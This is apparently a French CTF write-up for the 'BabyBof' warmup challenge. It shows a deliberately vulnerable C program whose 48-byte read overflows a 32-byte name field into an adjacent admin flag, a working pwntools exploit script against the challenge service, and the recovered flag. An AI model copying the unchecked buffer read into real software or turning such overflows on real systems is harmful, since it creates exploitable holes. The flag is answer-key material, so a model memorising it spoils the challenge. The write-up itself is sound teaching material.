# BabyBof — Warmup (pwn, id 77)

- **ID :** 77
- **Catégorie :** warmup
- **Type :** dynamic
- **Service :** `nc warmup-baby-bof.challenges.bsides.shellmates.club 12002`
- **Fichiers fournis :** `dist.zip` (`main.c`, `Dockerfile`, binaire `chall`)

> Only admins get the flag. Tell me your name.

Le service nous demande notre nom puis affiche « Admins only. », sauf si nous sommes admin. Bonne nouvelle : le dossier fourni contient tout le code source. C'est un challenge d'introduction au débordement de tampon sur la pile (*stack buffer overflow*), avec une structure de données dont les champs sont adjacents en mémoire.

## Le bug dans la structure `user`

Le programme vulnérable tient en quelques lignes :

```c
struct user {
    char name[32];
    int admin;
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    struct user u = {0};

    printf("Name: ");
    read(0, u.name, 48);

    if (u.admin)
        win();
    puts("Admins only.");
    return 0;
}
```

Deux détails suffisent à comprendre l'exploitation. D'abord, la structure `u` place `name` (32 octets) immédiatement suivi de `admin` (un `int` de 4 octets) : l'offset de `admin` est donc `0x20`, soit 32. Ensuite, la lecture fait `read(0, u.name, 48)` alors que `name` ne fait que 32 octets. On peut donc écrire jusqu'à 16 octets au-delà de `name`, ce qui recouvre largement les 4 octets de `u.admin`.

Le programme initialise `u` à zéro avec `struct user u = {0}`, donc `u.admin` vaut 0 par défaut. Pour passer le test `if (u.admin)`, il suffit de rendre ce champ non nul : n'importe quelle valeur différente de zéro fonctionne, pas seulement 1.

On jette un œil aux protections du binaire :

```text
$ file chall
chall: ELF 64-bit LSB pie executable, x86-64, ..., not stripped

$ checksec --file=chall      # via pwntools : ELF('./chall').checksec()
RELRO: Full RELRO
Stack: No canary found
NX: Enabled
PIE: Enabled
```

Peu importe le PIE ici : on ne cherche pas à détourner l'exécution vers une adresse arbitraire. On modifie simplement une variable voisine sur la pile, et le programme appelle lui-même `win()`.

![Ghidra — décompilation de main() pour BabyBof](img/bsides/ghidra-babybof.png)

*Capture Ghidra : `main()` appelle `win()` si le champ `admin` de la structure est non nul.*

## Construire le payload

Le principe est très direct. On envoie :

- 32 octets quelconques pour remplir entièrement `name` ;
- 4 octets pour `admin`, par exemple `p32(1)` (`\x01\x00\x00\x00`).

Les octets 32 à 35 du flux arrivent donc exactement sur `u.admin`. Petit détail : `p32(1)` fait 4 octets, la taille exacte d'un `int` ; utiliser `p64(1)` écrirait 8 octets et déborderait plus loin sur la pile sans nécessité. De même, il faut attendre le prompt `Name: ` avec `recvuntil` avant d'envoyer le payload pour que la lecture consomme bien nos octets au bon moment.

Le script complet, dans `challenges/warmup/babybof/solve.py`, gère à la fois le service distant et le binaire local :

```python
#!/usr/bin/env python3
from pwn import *
import sys, os, re
os.chdir(os.path.dirname(os.path.abspath(__file__)))

context.log_level = 'info'

HOST = "warmup-baby-bof.challenges.bsides.shellmates.club"
PORT = 12002

def main():
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    # struct user { char name[32]; int admin; };
    # read(0, u.name, 48) : 32 octets remplissent name, les 4 suivants écrasent admin
    p.recvuntil(b"Name: ")
    p.send(b"A" * 32 + p32(1))
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

On peut le lancer contre le service distant (ou avec l'argument `local` pour tester sur `./chall`) :

```bash
$ python3 solve.py
[+] Opening connection to warmup-baby-bof.challenges.bsides.shellmates.club on port 12002: Done
shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
FLAG: shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
[*] Closed connection to warmup-baby-bof.challenges.bsides.shellmates.club port 12002
```

Quand `main()` arrive sur `if (u.admin)`, la valeur lue dans les 4 octets qui suivent `name` vaut 1, donc la condition est vraie et `win()` ouvre `flag.txt` avant de l'écrire sur la sortie standard. Le flag récupéré est :

```
shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
```
